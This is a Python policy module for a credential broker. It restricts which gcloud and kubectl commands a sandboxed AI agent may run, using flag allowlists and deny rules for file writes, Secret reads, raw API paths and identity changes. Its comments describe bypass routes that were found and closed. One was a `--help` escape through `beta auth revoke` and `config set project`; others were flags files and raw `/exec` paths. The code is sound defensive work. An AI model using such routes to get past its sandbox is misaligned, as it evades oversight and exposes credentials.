        "--project", "--format", "--filter", "--region", "--zone",
        "--location", "--account", "--configuration", "--verbosity",
        "--billing-project", "--sort-by", "--limit", "--trace-token",
        "--flatten", "--access-token-file", "-z", "--page-size", "--freshness",
        "--cluster", "--model",
        # `asset search-all-resources` selectors: the reconcile passes both, and
        # a verb whose flags are not listed is admitted and unreachable at once
        # (see the `logging read` note below).
        "--scope", "--asset-types",
        # `logging read` selectors. The command was allowlisted without them,
        # which refused every spelling the repo actually ships: both
        # log-autoscaler-events.sh scripts pass `--order=asc`, and the two
        # gke-workload-troubleshooting skills pass `--start-time`/`--end-time`.
        # Those scripts also discard stderr and treat empty output as "no
        # events yet", so the refusal was silent — the poll loop slept forever.
        "--order", "--start-time", "--end-time",
        # The spellings the stockout SOP actually passes to the two entries
        # added for it, and `machine-types list` uses --zones (plural; --zone
        # alone was listed). An allowlist entry whose flags are not here is
        # unreachable.
        "--instance-selection-machine-types", "--size", "--types", "--zones",
        "--machine-type", "--provisioning-model", "--target-distribution-shape",
        "--instance-selection",
        # capacity-obtainability's Flex-Start capacity probe adds a run duration.
        # Without the arity entry the allowlisted command is unreachable.
        "--max-run-duration",
        # capacity-obtainability's Future-windows probe: the flags `advice
        # calendar-mode` takes, from its gcloud synopsis (verified against
        # SDK help and a live call). The verb path was allowlisted with the
        # other advice entries, but with none of its flags listed here every
        # spelling the skill emits was refused -- the --max-run-duration trap
        # again. --machine-type and --region were already present above.
        # The networking collector reads `routers get-nat-mapping-info` once
        # per gateway, scoped with --nat-name: unscoped, the read returns every
        # VM behind every gateway on the router. The verb was allowlisted, but
        # without this entry the only spelling the collector emits was refused.
        "--nat-name",
        "--tpu-version", "--chip-count", "--workload-type", "--vm-count",
        "--local-ssd", "--duration-range", "--start-time-range",
        "--end-time-range", "--location-policy",
        # `compute routers list` scopes by --regions (plural), the router
        # analogue of the --zones trap above.
        "--regions",
        # `compute instances get-serial-port-output --port=1`, as the GCE
        # fleet SOP writes it. Port 1 is the console the startup-script
        # messages land on, so the flag is the check rather than a detail --
        # and unlisted it refused the command as gcp.unreadable-command
        # before the allowlist entry was consulted at all, which is the same
        # trap --zones and --machine-type above were added for.
        "--port",
        # `billing budgets list` requires it. Listed here for its arity only:
        # _BILLING_ACCOUNT_VERB below is the one command that may pass it.
        "--billing-account",
        # `container ai profiles manifests create` selectors, from its gcloud
        # synopsis. --output-path is deliberately absent from this set and
        # refused outright below; the rest only shape the rendered YAML.
        "--model-server", "--model-server-version", "--model-bucket-uri",
        "--accelerator-type", "--serving-stack", "--serving-stack-version",
        "--target-itl-milliseconds", "--target-ntpot-milliseconds",
        "--target-ttft-milliseconds", "--use-case", "--namespace", "--output",
        # `recommender recommendations list` and `recommender insights list` selectors.
        "--recommender", "--insight-type",
        # `alpha services quota list` requires both: the service whose quotas
        # are read and the consumer (`projects/<id>`) they belong to.
        "--service", "--consumer",
    }
)

# gcloud flags that write a file wherever the caller points them. The command
# runs in the sidecar, so the file lands in the container holding the
# credentials rather than in the agent's workspace, and an agent that can
# choose the path can overwrite gcloud's own configuration -- the identity
# material --account and --configuration are refused for naming. The shared
# workspace is already writable by the agent directly, so refusing this costs
# a caller nothing it cannot get by redirecting stdout in its own shell. This
# is the gcloud half of the rule _KUBECTL_FILE_WRITE_FLAGS states for kubectl.
_GCLOUD_FILE_WRITE_FLAGS = frozenset({"--output-path", "--log-http-log-file"})

# `asset search-all-resources` is admitted for one asset type: the reconcile reads GKE
# clusters and nothing else, and the verb without the constraint would let any argv
# behind the broker enumerate every resource type in a container's asset index across
# every project the operator granted `roles/cloudasset.viewer` on.
_ASSET_SEARCH_VERB = ("asset", "search-all-resources")
_ASSET_SEARCH_TYPE_FLAG = "--asset-types"
_ASSET_SEARCH_REQUIRED_TYPE = "container.googleapis.com/Cluster"

# `recommender recommendations list` and `recommender insights list` are held to the exact
# recommender and insight-type IDs the cost and upgrade-readiness audits read. `roles/recommender.viewer`
# covers every recommender and insight type in a scoped project (including IAM, firewall, and
# service-account recommenders), so this allowlist is what keeps unrelated recommender surfaces
# closed to the sandbox.
_RECOMMENDER_RECOMMENDATIONS_LIST_VERB = ("recommender", "recommendations", "list")
_RECOMMENDER_INSIGHTS_LIST_VERB = ("recommender", "insights", "list")
_RECOMMENDER_FLAG = "--recommender"
_INSIGHT_TYPE_FLAG = "--insight-type"
_RECOMMENDER_TYPE_REQUIRED_RULE = "gcp.recommender-type-required"
_INSIGHT_TYPE_REQUIRED_RULE = "gcp.insight-type-required"
RECOMMENDER_ALLOWED_RECOMMENDERS: frozenset[str] = frozenset(
    {
        "google.compute.instance.MachineTypeRecommender",
        "google.compute.instance.IdleResourceRecommender",
        "google.compute.disk.IdleResourceRecommender",
        "google.compute.address.IdleResourceRecommender",
        "google.container.DiagnosisRecommender",
    }
)
RECOMMENDER_ALLOWED_INSIGHT_TYPES: frozenset[str] = frozenset(
    {
        "google.container.DiagnosisInsight",
    }
)

# `alpha services quota list` is held to the read the capacity skills and the stockout SOP give:
# the compute service's quotas, for one project. `--consumer` also takes `folders/<id>` and
# `organizations/<id>`, scopes above a project, and `--service` any API, so the verb without
# these constraints would read further than any shipped caller asks. `--consumer` is a scope
# selector, so it is refused on every other command too, as `--billing-account` is.
_QUOTA_LIST_VERB = ("alpha", "services", "quota", "list")
_QUOTA_SERVICE_FLAG = "--service"
_QUOTA_CONSUMER_FLAG = "--consumer"
QUOTA_LIST_ALLOWED_SERVICES: frozenset[str] = frozenset({"compute.googleapis.com"})
# A project consumer: `projects/` and one project id, in the characters a project id takes
# (plain, domain-scoped `example.com:p`, or numeric), or the `<project>` placeholder the
# proxy's quota hint gives when it has no id to fill in (gcloud refuses it as an id). A
# folder, an organization, a longer path, a dot segment or an escaped character is refused.
QUOTA_PROJECT_CONSUMER_RE = re.compile(r"projects/(?:<project>|[a-z0-9](?:[a-z0-9.:-]*[a-z0-9])?)\Z")
_QUOTA_SERVICE_RULE = "gcp.quota-service-required"
_QUOTA_CONSUMER_RULE = "gcp.quota-consumer-project"

# `--billing-account` names a scope above a project. _GCLOUD_FLAGS_WITH_VALUE is one list for every
# command, so the flag `billing budgets list` requires was also read on every other allowlisted
# command, and `logging read` takes it: with it the read is of a billing account's logs, where the
# selectors beside it (--folder, --organization, --bucket, --view, --resource-names) were never
# listed and stay refused. So the flag passes on the one command it was listed for and is refused
# on every other read, which also keeps it from a command allowlisted later that happens to take
# it. IAM is still the outer bound either way.
_BILLING_ACCOUNT_FLAG = "--billing-account"
_BILLING_ACCOUNT_VERB = ("billing", "budgets", "list")
_BILLING_ACCOUNT_RULE_ID = "gcp.billing-account-forbidden"
_BILLING_ACCOUNT_REASON = (
    "--billing-account selects a billing account, a scope above a project, and is allowed on "
    "`gcloud billing budgets list` only."
)
_BILLING_ACCOUNT_REMOVAL = "Remove it; to read one project's logs or resources, pass --project."

# gcloud boolean global flags that do not consume the following argument.
# These are enumerated from gcloud help and are boolean **at the global parser
# level only**. -v and --version are value-taking in some subcommands like
# `gcloud app` or `gcloud firebase test`, so if those trees are ever added to
# the allowlist, the boolean assumption reopens the hole. An unknown flag is
# still rejected as unreadable, but known boolean flags do not hide the
# command path.
_GCLOUD_BOOLEAN_FLAGS = frozenset(
    {
        "--quiet", "-q", "--version", "-v", "--help", "-h",
        # get-credentials endpoint selectors. Both are boolean, and both are
        # missing here until something refuses a cluster nobody could reach
        # any other way: an unlisted flag makes the whole command unreadable,
        # so `get-credentials --dns-endpoint` is refused as gcp.unreadable-
        # command before the allowlist entry for it is ever consulted. DNS
        # endpoints are how the shipped gke-networking skill reaches a
        # control plane without a public IP, which is exactly the cluster
        # where there is no fallback spelling.
        "--dns-endpoint", "--internal-ip",
        # The one spelling gke-app-onboarding ships for `artifacts docker
        # images describe`; without it the entry granting that read was
        # unreachable.
        "--show-package-vulnerability",
        # The scope selector on every `gcloud compute` verb. A global address
        # or forwarding rule cannot be named without it -- gcloud answers
        # "Underspecified resource ... Specify one of the [--global, --region]
        # flags" -- so `compute addresses describe` and `compute
        # forwarding-rules describe`, both allowlisted above, were granted for
        # regional resources only. §3.5 and §3.6 of
        # governance/fleet_wide_cost_analysis_sop.md tell the agent to confirm
        # an idle address or an orphaned forwarding rule with a describe before
        # releasing it, and for a global object that confirm step was refused.
        # --region and --zone are in _GCLOUD_FLAGS_WITH_VALUE; this is the
        # third member of that trio and the only one that takes no value. No
        # file in the tree spells `--global` today: the SOP writes the scope as
        # a placeholder, and the fleet-waste collector that follows this change
        # emits it.
        "--global",
    }
)


#: Surfaces where `--help` does not buy its way past the allowlist.
#:
#: The help escape below rests on gcloud short-circuiting to a synopsis before
#: it acts. That was measured and it holds -- but it is gcloud's behaviour, not
#: this module's, so the question worth asking is what happens on the day some
#: surface parses `--help` late. For an API-calling verb the answer is nothing:
#: `container clusters delete --help` that failed to short-circuit would reach
#: GCP as the agent's own identity, which holds no delete permission on
#: anything (`tests/test_agent_iam_ceiling.py` pins that ceiling). IAM is the
#: backstop and the allowlist is defence in depth.
#:
#: These have no IAM backstop. They change local state inside the pod -- the
#: active project, the active credentials, the installed toolchain -- and need
#: no IAM permission to do it, so a short-circuit failure here is directly
#: exploitable and silently repoints or re-identifies every command that runs
#: afterwards. `init` is here for the same reason and not because anything
#: measured it: it runs an auth flow and rewrites the active configuration,
#: which is `auth` and `config` in one word.
#:
#: `credentialProxyPolicyJSON` in the operator covers part of this, and only
#: part: it names `auth (login|activate-service-account)` and
#: `components (install|update|remove)` by pattern, and of `config` only
#: `config-helper` (gcp.config-helper-disclosure), never `set` or `unset`.
#: Measured against the deployed proxy on 2026-09-01, three
#: commands passed that document and were allowed by this module's escape --
#: `gcloud auth revoke --help`, `gcloud config set project <other> --help`, and
#: `gcloud config unset project --help`. The first logs the agent out of its own
#: service account; the second repoints every gcloud call that follows. So the
#: exclusion is load-bearing here, not defence in depth, and a reader should not
#: infer from the two rules above that the proxy already has this covered.
#:
#: Excluding them costs nothing anyone asked for. The SOP that motivated the
#: escape wants flag syntax for `container clusters update`. One skill does run
#: one of these surfaces -- `gke-app-onboarding`'s SKILL.md runs `gcloud auth
#: configure-docker <region>-docker.pkg.dev --quiet` -- but that is a bare
#: invocation, not a `--help` read: the allowlist refused it before this escape
#: existed and refuses it now, so the exclusion takes nothing away from it.
_NO_HELP_ESCAPE_SURFACES = frozenset({"auth", "components", "config", "init"})

#: The two spellings gcloud accepts for a documentation read; the same pair is in
#: _GCLOUD_BOOLEAN_FLAGS so the words walker steps over them.
_GCLOUD_HELP_FLAGS = _HELP_FLAGS  # the same two words, read by the gcloud surface walk

#: gcloud's release-track words, which precede the surface rather than being one.
#:
#: `gcloud beta auth revoke` is `auth revoke` on the beta track, so a surface
#: test that reads the first word alone reads `beta` and matches nothing. That
#: was the hole: measured on 2026-09-01, `gcloud auth revoke --help` was refused
#: and `gcloud beta auth revoke --help` was allowed, and the same one-word
#: prefix walked past the exclusion for `config set`, `config unset` and
#: `components update`. Two of those -- `beta auth revoke` and every `config`
#: verb -- are exactly the cases the block above says the proxy document does
#: not cover, so the prefix defeated the exclusion precisely where it was the
#: only gate.
_GCLOUD_RELEASE_TRACKS = frozenset({"alpha", "beta"})
# How many words of a gcloud argv, past a release track, the refusal's verb tuple
# keeps: three, so a three-word surface's positional (a disk or cluster name)
# never reaches the log hint or the shim's verb line (a shorter surface's
# first positional does). The write surfaces whose verb is the fourth word keep
# it when that word is one of these, which no positional is named.
_GCLOUD_VERB_WORDS = 3
_GCLOUD_FOURTH_WORD_VERBS = frozenset(
    {"create", "delete", "update", "patch", "resize", "set-autoscaling", "rolling-action",
     "set-iam-policy", "add-iam-policy-binding", "remove-iam-policy-binding"}
)
# The one rule whose refusal carries a render flag (``local_render``).
KUBERNETES_READ_ONLY_RULE = "kubernetes.read-only"
KUBERNETES_SECRET_READ_RULE = "kubernetes.secret-read-forbidden"
_KUBECTL_SECRET_READ_VERBS: frozenset[tuple[str, ...]] = frozenset(
    {("get",), ("describe",), ("events",), ("wait",)}
)
_KUBECTL_MANIFEST_INPUT_FLAGS: frozenset[str] = frozenset(
    {"-f", "--filename", "-k", "--kustomize"}
)
_KUBECTL_SECRET_READ_MESSAGE = (
    "Reading Kubernetes Secrets through the credential broker is refused; "
    "route kubectl through kube-proxy to read redacted Secret metadata. "
    + _ACTION_BOUNDARY_NOTICE
)

# `kubectl get --raw <path>` sends the path to the API server as it stands,
# which is how the fleet collectors page a large kind 500 objects at a time
# (collector_run.paged_list) instead of one `-A -o json` dump the broker's
# output cap cuts. It is also the one read whose target the verb table above
# cannot see: a raw path can name a subresource (`/proxy`, `/exec`, `/log`),
# a single Secret, or an absolute URL. So the flag is held to one shape: a
# relative collection path on an allowlisted kind, with the list verb's own
# query keys and nothing else, on `get` alone. Checked once the verb has
# passed the read table, so a refused raw read names this rule rather than
# passing as a `get`, and a write carrying `--raw` is still refused as a write.
KUBERNETES_RAW_PATH_RULE = "kubernetes.raw-path"
KUBECTL_RAW_FLAG = "--raw"
# The list verb's paging and selection parameters. `watch` is not here (it
# holds a broker slot until the deadline), nor is anything a subresource takes.
KUBECTL_RAW_QUERY_KEYS = frozenset(
    {"limit", "continue", "labelSelector", "fieldSelector", "resourceVersion", "resourceVersionMatch"}
)
# The collections a raw read may page, as canonical cluster-wide paths; a
# namespaced spelling (`/api/v1/namespaces/<ns>/pods`) is admitted when its
# cluster-wide form is here. These are the kinds the fleet collectors and the
# upgrade reports page through (collector_run.LIST_KINDS names each with its
# group and version, and test_collector_run holds the two tables together).
# `secrets` is never added: a raw read bypasses nothing else, and that is the
# one kind whose body is a credential.
KUBECTL_RAW_COLLECTIONS: frozenset[str] = frozenset(
    {
        "/api/v1/events",
        "/api/v1/limitranges",
        "/api/v1/namespaces",
        "/api/v1/nodes",
        "/api/v1/persistentvolumeclaims",
        "/api/v1/persistentvolumes",
        "/api/v1/pods",
        "/api/v1/resourcequotas",
        "/api/v1/serviceaccounts",
        "/api/v1/services",
        "/apis/admissionregistration.k8s.io/v1/mutatingwebhookconfigurations",
        "/apis/admissionregistration.k8s.io/v1/validatingwebhookconfigurations",
        "/apis/apps/v1/daemonsets",
        "/apis/apps/v1/deployments",
        "/apis/apps/v1/replicasets",
        "/apis/apps/v1/statefulsets",
        "/apis/autoscaling/v2/horizontalpodautoscalers",
        "/apis/batch/v1/cronjobs",
        "/apis/batch/v1/jobs",
        "/apis/discovery.k8s.io/v1/endpointslices",
        # The metrics API's two collections: capacity-obtainability's SKILL.md
        # reads node usage through `kubectl get --raw /apis/metrics.k8s.io/v1beta1/nodes`.
        "/apis/metrics.k8s.io/v1beta1/nodes",
        "/apis/metrics.k8s.io/v1beta1/pods",
        "/apis/networking.k8s.io/v1/ingresses",
        "/apis/networking.k8s.io/v1/networkpolicies",
        # Istio's ServiceEntries, for fleet-audit §2.19: `v1` from Istio 1.22,
        # `v1beta1` before it. No other Istio kind is admitted.
        "/apis/networking.istio.io/v1/serviceentries",
        "/apis/networking.istio.io/v1beta1/serviceentries",
        "/apis/policy/v1/poddisruptionbudgets",
        "/apis/rbac.authorization.k8s.io/v1/clusterrolebindings",
        "/apis/rbac.authorization.k8s.io/v1/clusterroles",
        "/apis/rbac.authorization.k8s.io/v1/rolebindings",
        "/apis/rbac.authorization.k8s.io/v1/roles",
        "/apis/storage.k8s.io/v1/storageclasses",
    }
)
# Config Connector's kinds, for fleet-audit §2.12 (kcc_health.py): the
# collector finds them through discovery, a few hundred kinds across one API
# group per Google Cloud service, so they are admitted by group rather than
# listed. Every collection in a group ending in one of these suffixes may be
# paged; a plain `kubectl get <kind> -A -o json` already reads the same
# objects, so the raw path reads nothing a get does not.
KUBECTL_RAW_GROUP_SUFFIXES: tuple[str, ...] = (".cnrm.cloud.google.com",)
# Read-only endpoints that are not collections and that shipped skills name
# verbatim: gke-upgrades reads the API server's own metrics through
# `kubectl get --raw /metrics`. Admitted as exact paths, with no query, so the
# rule keeps every other non-collection path (`/proxy`, `/exec`, `/logs`,
# `/healthz` verbosity switches) closed. They are the shell role's: this
# rule takes no role, so the broker's session walker and the profile
# confinement refuse a `--raw` that names one (`kubectl_raw_endpoint`) before
# the rule reads it.
KUBECTL_RAW_ENDPOINTS: frozenset[str] = frozenset({"/metrics"})
# One path segment as Kubernetes names resources and namespaces: lowercase
# DNS-label characters, so `..`, an empty segment (`//`), a backslash, a
# percent sign left after decoding, a scheme or a host all fail to match.
_RAW_SEGMENT = r"[a-z0-9][a-z0-9-]*"
_RAW_GROUP = r"[a-z0-9][a-z0-9.-]*"
_RAW_VERSION = r"v[0-9]+(?:(?:alpha|beta)[0-9]+)?"
_RAW_PATH_RE = re.compile(
    rf"^(?P<prefix>/api/v1|/apis/(?P<group>{_RAW_GROUP})/{_RAW_VERSION})"
    rf"(?:/namespaces/{_RAW_SEGMENT})?/(?P<resource>{_RAW_SEGMENT})$"
)
# What a selector or a continue token is made of once percent-decoded: label
# and field selectors (`a.b/c!=d,e in (f,g)`), a resource version, a
# base64 token. Nothing that re-shapes a URL.
_RAW_QUERY_VALUE_RE = re.compile(r"^[A-Za-z0-9 _.,=:!/+()*-]*$")
# The widest decimal an int64 `limit` can be (`metav1.ListOptions.Limit`); a
# longer value is refused before `int()` reads it, because Python 3.11 raises
# on a string past `sys.int_info.default_max_str_digits` and this policy
# never raises.
_RAW_LIMIT_MAX_DIGITS = 19
# A percent-escape in a raw path or query, decoded here rather than by
# `urllib.parse`: the conformance suite holds this module to imports that
# cannot reach a file or a socket (tests/conformance, C3), and `urllib` is on
# its list. The decoder below is `unquote` for the one job it has here: bytes
# from each `%XX`, UTF-8 with replacement for what does not decode.
_PERCENT_ESCAPE_RE = re.compile(r"%[0-9A-Fa-f]{2}")
_PERCENT = "%"
_PERCENT_ESCAPE_BASE = 16
_PERCENT_DECODE_ENCODING = "utf-8"
_PERCENT_DECODE_ERRORS = "replace"
# The query string's separators, as `urllib.parse.parse_qsl` reads them: `&`
# between pairs, `=` between a key and its value, `+` for a space.
_QUERY_PAIR_SEPARATOR = "&"
_QUERY_KEY_VALUE_SEPARATOR = "="
_QUERY_PLUS = "+"
_QUERY_SPACE = " "
# What separates a raw value's path from its query.
_RAW_QUERY_SEPARATOR = "?"
_RAW_SHAPE = (
    "kubectl get --raw reads one API collection: a relative /api/v1/<resource> or "
    "/apis/<group>/<version>/<resource> path, optionally under /namespaces/<name>, on a "
    "kind the fleet collectors page through or in a Config Connector group "
    "(" + ", ".join(f"*{suffix}" for suffix in KUBECTL_RAW_GROUP_SUFFIXES) + "), "
    "with only the list query keys "
    + ", ".join(sorted(KUBECTL_RAW_QUERY_KEYS))
    + "; or exactly "
    + ", ".join(sorted(KUBECTL_RAW_ENDPOINTS))
    + "."
)


def _gcloud_has_flags_file(argv: list[str]) -> str | None:
    """Return '--flags-file' if found in argv, or None otherwise.

    --flags-file reads flags from a YAML file, so flags in that file (like
    --impersonate-service-account) never appear in argv and cannot be checked
    by _refuses_impersonation. The file itself is under the agent's control,
    so we cannot safely scan it: the agent could rewrite it between our check
    and gcloud's read, a race we cannot win. Refusing it outright is the only
    safe option.

    This is *not* the mechanism credential_proxy.py uses for `--kubeconfig`.
    That flag is rerouted, not refused: the proxy reads one string out of the
    named file and regenerates the document, so the agent keeps the ability to
    name a cluster while the content it authored is never opened. Rerouting
    works there because a kubeconfig has exactly one field the proxy needs and
    can rebuild the rest from the GKE API. A flags file has no such shape --
    there is nothing to regenerate it from -- so refusal is all that is left.

    An earlier version of this comment described the two as one mechanism, and
    that conflation is how `--kuberc` was missed for five review rounds: it is a
    flags file wearing kubectl's clothes, and "we handle config files by
    rerouting them" made it look already covered. See _kubectl_has_kuberc.
    """
    for token in argv[1:]:
        name, _, _ = token.partition("=")
        if name == "--flags-file":
            return "--flags-file"
    return None


def _gcloud_writes_a_file(argv: list[str]) -> str | None:
    """Return the file-writing flag found in ``argv``, or None.

    Checked before the command path is read, like the --flags-file and identity
    rules above it: the flag is refused wherever it appears and whatever the
    command turns out to be, so a new allowlist entry cannot quietly bring a
    file write along with it.
    """
    for token in argv[1:]:
        name, _, _ = token.partition("=")
        if name in _GCLOUD_FILE_WRITE_FLAGS:
            return name
    return None


def _gcloud_names_flag(argv: list[str], flag: str) -> bool:
    """Whether any token is `flag` in either spelling. Any token, a flag's value included: gcloud
    reads a token of that shape as the flag wherever it stands."""
    return any(token.partition("=")[0] == flag for token in argv[1:])


def _asset_search_type(argv: list[str]) -> str | None:
    """The value of --asset-types in either spelling, or None when absent or repeated with two values."""
    values: list[str] = []
    for i, token in enumerate(argv):
        if token.startswith(_ASSET_SEARCH_TYPE_FLAG + "="):
            values.append(token.split("=", 1)[1])
        elif token == _ASSET_SEARCH_TYPE_FLAG and i + 1 < len(argv):
            values.append(argv[i + 1])
    return values[0] if len(values) == 1 else None


def _gcloud_single_flag_value(argv: list[str], flag: str) -> str | None:
    """The single value supplied for `flag` in either spelling, or None when absent, empty, or repeated.

    Walks argv with the same arity rules as `_gcloud_words_and_flag` so a value
    belonging to another flag is not mistaken for `flag`, and also counts raw
    token names across `argv[1:]` so a second occurrence hidden behind another
    value-taking flag cannot smuggle a disallowed value past the check.
    """
    if sum(1 for token in argv[1:] if token.partition("=")[0] == flag) != 1:
        return None
    values: list[str | None] = []
    index = 1
    while index < len(argv):
        token = argv[index]
        if token.startswith("-"):
            name, separator, value = token.partition("=")
            if name in _GCLOUD_BOOLEAN_FLAGS:
                index += 1
                continue
            if name in _GCLOUD_FLAGS_WITH_VALUE:
                if name == flag:
                    if separator:
                        values.append(value)
                    elif index + 1 < len(argv):
                        values.append(argv[index + 1])
                    else:
                        values.append(None)
                if not separator:
                    index += 1
                index += 1
                continue
            return None
        index += 1
    if len(values) != 1 or not values[0]:
        return None
    return values[0]


def _gcloud_verb_tuple(words: list[str]) -> tuple[str, ...]:
    """The surface words a refusal names: three past a release track, a fourth when it is a
    write verb that sits that deep (``compute instance-groups managed resize``)."""
    surface = words[1:] if words and words[0] in _GCLOUD_RELEASE_TRACKS else list(words)
    keep = _GCLOUD_VERB_WORDS + (1 if len(surface) > _GCLOUD_VERB_WORDS and surface[_GCLOUD_VERB_WORDS] in _GCLOUD_FOURTH_WORD_VERBS else 0)
    return tuple(surface[:keep])


def _gcloud_words_and_flag(argv: list[str]) -> tuple[list[str] | None, str | None]:
    """The bare words of a gcloud argv, and the offending unknown flag if any.

    Returns (words, None) on success, or (None, flag_name) if the command is
    unreadable due to an unknown flag. A flag we do not recognize could have
    arbitrary arity; claim the command is unreadable, fail-closed.
    """
    words: list[str] = []
    index = 1
    while index < len(argv):
        token = argv[index]
        if token.startswith("-"):
            name, separator, _ = token.partition("=")
            # Check if it's a known boolean flag (doesn't consume next token).
            if name in _GCLOUD_BOOLEAN_FLAGS:
                index += 1
                continue
            # Check if it's a known flag that consumes a value.
            if name in _GCLOUD_FLAGS_WITH_VALUE:
                # If it has =, the value is in this token. If not, skip next token.
                if not separator:
                    index += 1
                index += 1
                continue
            # Unknown flags are rejected so that a new gcloud release with a
            # flag we don't know the arity of does not silently bypass this
            # gate. The flag could take a value and hide the command path.
            return None, name
        words.append(token)
        index += 1
    return words, None


def _gcloud_surface(words: list[str]) -> str | None:
    """The surface a gcloud argv addresses, looking past any release track.

    Returns None when the argv names no surface at all -- bare `gcloud`, or a
    track word with nothing after it. Both are topic listings, so a caller
    testing membership in a deny set gets the same answer it gave before.
    """
    for word in words:
        if word not in _GCLOUD_RELEASE_TRACKS:
            return word
    return None


def _gcloud_help_token(token: str) -> bool:
    """Is token a help request: a bare --help/-h, or one valued true?

    Any other value, empty included, is not a help request. The empty value is
    excluded here, unlike the kubectl reading, because "" in
    _BOOLEAN_TRUE_SPELLINGS stands for the bare flag there.
    """
    name, separator, value = token.partition("=")
    if name not in _GCLOUD_HELP_FLAGS:
        return False
    return not separator or (value != "" and value.lower() in _BOOLEAN_TRUE_SPELLINGS)


def _gcloud_asks_for_help(argv: list[str]) -> bool:
    """Does argv carry --help or -h in flag position?

    `gcloud <anything> --help` prints a synopsis and exits without contacting
    the API, so the verb after it is a topic rather than an action -- but the
    allowlist reads the verb and nothing else, so `container clusters update
    --help` was refused as a write. The security-patch SOP tells the agent to
    confirm a remediation flag's syntax with `--help` before recording it, and
    the refusal came back worded as a denial of the *update*, which is a
    confusing thing to read when you asked for documentation.

    Walks argv exactly the way _gcloud_words_and_flag does, so a `--help`
    standing as another flag's value (`--format --help`) is not mistaken for
    the flag itself, and an unknown flag ends the walk rather than being
    stepped over -- its arity is unknown, so nothing after it can be trusted
    and the caller's unreadable-command refusal is the right answer.
    """
    index = 1
    while index < len(argv):
        token = argv[index]
        if not token.startswith("-"):
            index += 1
            continue
        name, separator, _ = token.partition("=")
        if name in _GCLOUD_HELP_FLAGS:
            if _gcloud_help_token(token):
                return True
            index += 1
            continue
        if name in _GCLOUD_BOOLEAN_FLAGS:
            index += 1
            continue
        if name in _GCLOUD_FLAGS_WITH_VALUE:
            if not separator:
                index += 1
            index += 1
            continue
        return False
    return False


def _gcloud_is_read_only(words: list[str]) -> bool:
    """Is the command a listed read-only gcloud command?

    Args:
        words: The words from _gcloud_words_and_flag(). The caller ensures this
            is not None.

    The command path must match exactly a tuple in GCLOUD_READ_COMMANDS.
    Positional arguments after the verb are allowed: `container clusters
    get-credentials my-cluster` matches the path `(container, clusters,
    get-credentials)` and ignores the cluster name.
    """
    # A prefix of the words must exactly match a listed command. This allows
    # positional arguments after the command: get-credentials my-cluster matches
    # (container, clusters, get-credentials).
    #
    # The scan stops at the longest listed command rather than at len(words).
    # Every longer prefix is a tuple no entry can equal, and building and
    # hashing it made a refusal cost O(n^2) in the number of argv words. Nothing
    # upstream bounds that count -- credential_proxy caps the request body, not
    # the list length, and a 1 MiB body holds ~260k words -- so a single
    # unmatched command could hold the sidecar's CPU for minutes. The proxy
    # process also carries the Chat relay and the Slack socket client, and
    # policy evaluation has no timeout around it (timeout_seconds bounds the
    # subprocess, which a refusal never reaches).
    longest = min(len(words), _LONGEST_GCLOUD_COMMAND)
    return any(tuple(words[:length]) in GCLOUD_READ_COMMANDS
               for length in range(1, longest + 1))


def _nearest_gcloud_read(words: list[str]) -> str | None:
    """The admitted read the typed command path misspells, or None.

    Args:
        words: The words from _gcloud_words_and_flag(), already found not to be
            a listed read.

    A candidate ends in the typed path's last word (so `clusters upgrade` is
    never pointed at `clusters list`) and differs from it by one misspelt word
    at _NEAREST_READ_CUTOFF or closer, with at most one word added or dropped
    besides: `container fleet rollout-sequences list` names `container fleet
    rolloutsequences list`; a read of another group names nothing. A path
    longer than the longest listed read by more than one word is no
    misspelling of one, and the bound keeps the scan off the proxy's CPU.
    """
    if not words or len(words) > _LONGEST_GCLOUD_COMMAND + 1:
        return None
    best: tuple[float, str] | None = None
    for command in sorted(GCLOUD_READ_COMMANDS):
        if command[-1] != words[-1]:
            continue
        score = _misspelling_score(words, list(command))
        if score is not None and (best is None or score > best[0]):
            best = (score, " ".join(command))
    return None if best is None else best[1]


def _without_one_word(sequence: list[str]) -> list[list[str]]:
    """The sequence with each one word but its last removed."""
    return [sequence[:index] + sequence[index + 1:] for index in range(len(sequence) - 1)]


def _misspelling_score(typed: list[str], command: list[str]) -> float | None:
    """How closely `typed` misspells `command`: the ratio of the one word that
    differs (1.0 when the two differ by one added or dropped word alone), or
    None when they differ by more than that."""
    pairs = [(typed, command)]
    pairs += [(shorter, command) for shorter in _without_one_word(typed)]
    pairs += [(typed, shorter) for shorter in _without_one_word(command)]
    best: float | None = None
    for typed_words, command_words in pairs:
        if len(typed_words) != len(command_words):
            continue
        differing = [(a, b) for a, b in zip(typed_words, command_words) if a != b]
        if len(differing) > 1 or (not differing and typed_words is typed and command_words is command):
            continue
        score = 1.0 if not differing else difflib.SequenceMatcher(None, *differing[0]).ratio()
        if score >= _NEAREST_READ_CUTOFF and (best is None or score > best):
            best = score
    return best


def kubectl_canonical_flag_names(argv: list[str]) -> list[str]:
    """A kubectl argv with every long flag's name in the spelling kubectl looks up.

    kubectl reads `_` in a long flag's name as `-` (see _LONG_FLAG_PREFIX), so
    a table of hyphenated names matched against the argv as written reads
    another command than the one kubectl runs: `get pods --cache_dir=/x` named
    no refused flag. `_evaluate` judges the argv this returns, and then the
    argv as written, so each table holds one spelling and sees both.

    Only the name changes: the part of a `--` token before its first `=`. A
    value, a bare word and a single-dash token are returned as they came, and
    the result has the same length and order as the argv, so a caller's
    indexes hold.

    Every `--` token is read, a bare `--` does not end it, as the scans
    below read every token: pflag takes the element after a value-taking flag
    as its value even when that is `--`, so in `get -n -- --cache_dir=/x` the
    flag after it is still a flag. A token that kubectl reads as a value (the
    element after `-n`) and that starts with `--` gets its name part rewritten
    here as well, which costs nothing: the scans already judge such a token as
    the flag it may be, and this only makes them judge both spellings alike.

    This is the policy's reading, not a rewrite of the command. The broker
    runs the argv the caller sent, and kubectl applies the same mapping to it,
    so the two agree on which flag each token names.
    """
    canonical = list(argv[:1])
    for token in argv[1:]:
        if token.startswith(_LONG_FLAG_PREFIX) and _FLAG_WORD_SEPARATOR_ALIAS in token:
            name, separator, value = token.partition(_FLAG_VALUE_SEPARATOR)
            token = name.replace(_FLAG_WORD_SEPARATOR_ALIAS, _FLAG_WORD_SEPARATOR) + separator + value
        canonical.append(token)
    return canonical


def _kubectl_verb_and_flag(argv: list[str]) -> tuple[tuple[str, ...] | None, str | None]:
    """The kubectl verb sequence as kubectl reads the argv, and the offending unknown flag if any.

    `_kubectl_verb_and_flag_as_written` over the canonical flag names, so
    `--request_timeout 5s delete pod x` reads as `delete`, the verb kubectl
    runs. The broker and the runtime's refusal stop classify an argv with
    this. `_evaluate` asks for both readings and takes a refusal from either.
    """
    return _kubectl_verb_and_flag_as_written(kubectl_canonical_flag_names(argv))


